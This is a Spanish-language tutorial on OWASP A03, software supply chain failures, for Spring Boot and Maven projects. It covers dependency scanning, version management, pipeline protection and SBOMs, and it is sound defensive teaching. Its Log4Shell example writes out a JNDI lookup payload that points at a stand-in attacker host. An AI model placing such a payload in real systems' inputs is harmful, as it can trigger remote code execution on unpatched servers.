# 04 - A03: Software Supply Chain Failures (fallos en la cadena de suministro)

## ¿Qué es?

Tu aplicación no es solo tu código: un proyecto Spring Boot típico arrastra
**cientos de dependencias** (directas y transitivas), además de imágenes Docker,
plugins de Maven y el pipeline de CI/CD. Si una de esas piezas es vulnerable o
está comprometida, tu aplicación también lo está.

Categoría nueva en 2025: amplía la antigua "Vulnerable and Outdated Components"
para incluir también la **integridad del proceso de construcción**.

## Casos reales para recordar

| Caso | Qué pasó |
|---|---|
| **Log4Shell** (CVE-2021-44228) | Log4j 2 ejecutaba código remoto al registrar un texto como `${jndi:ldap://...}` |
| **Spring4Shell** (CVE-2022-22965) | Ejecución remota en Spring MVC sobre JDK 9+ empaquetado como WAR |
| **xz-utils** (2024) | Un mantenedor malicioso metió una puerta trasera en una librería de compresión |
| **Typosquatting** | Paquetes con nombres parecidos a los reales (`spring-boot-starter-securty`) |

## Qué hacer en un proyecto Maven

### 1. Ver tus dependencias

```bash
./mvnw dependency:tree
```

### 2. Escanear vulnerabilidades conocidas (CVE)

```xml
<plugin>
    <groupId>org.owasp</groupId>
    <artifactId>dependency-check-maven</artifactId>
    <version><!-- última versión estable --></version>
    <configuration>
        <failBuildOnCVSS>7</failBuildOnCVSS> <!-- rompe el build si hay CVE alta -->
    </configuration>
</plugin>
```

```bash
./mvnw org.owasp:dependency-check-maven:check
# El informe queda en target/dependency-check-report.html
```

Alternativas: **Dependabot** o **Renovate** en GitHub (abren PRs de actualización),
**Snyk**, **Trivy** (también escanea imágenes Docker).

### 3. Dejar que Spring gestione versiones

Usa el `spring-boot-starter-parent` o el BOM y **no fijes versiones a mano** de
librerías que Spring ya gestiona. Así, al subir Spring Boot de versión, se
actualizan juntas y compatibles.

### 4. Proteger el pipeline

- Fijar versiones exactas (nada de rangos como `[1.0,)`).
- Descargar solo de repositorios de confianza (Maven Central o un mirror interno).
- Revisar quién puede modificar el pipeline y los secretos de CI.
- Generar un **SBOM** (lista de componentes) con CycloneDX: `./mvnw org.cyclonedx:cyclonedx-maven-plugin:makeAggregateBom`.

## Ejemplo de riesgo con Log4Shell

```java
// Con Log4j 2.14 vulnerable, esta línea normal permitía ejecución remota
log.info("Usuario intentó login: {}", username);
// si username = "${jndi:ldap://atacante.com/a}"
```

El código del desarrollador era correcto: el fallo estaba en la librería. Por eso
importa saber **qué versiones usas** y actualizar rápido.

## Para practicar

1. Ejecuta `dependency:tree` en uno de tus proyectos y cuenta cuántas dependencias transitivas tienes.
2. Añade el plugin de Dependency-Check, ejecútalo y lee el informe HTML.
3. Crea un proyecto con una versión antigua de Spring Boot (por ejemplo 2.5.x) y compara el informe.
4. Activa Dependabot en un repositorio de GitHub tuyo.

## Resumen

- Tus dependencias son parte de tu superficie de ataque.
- Escanea con Dependency-Check, Dependabot o Trivy, y actualiza a menudo.
- Usa el BOM de Spring, fija versiones y protege el pipeline de CI/CD.
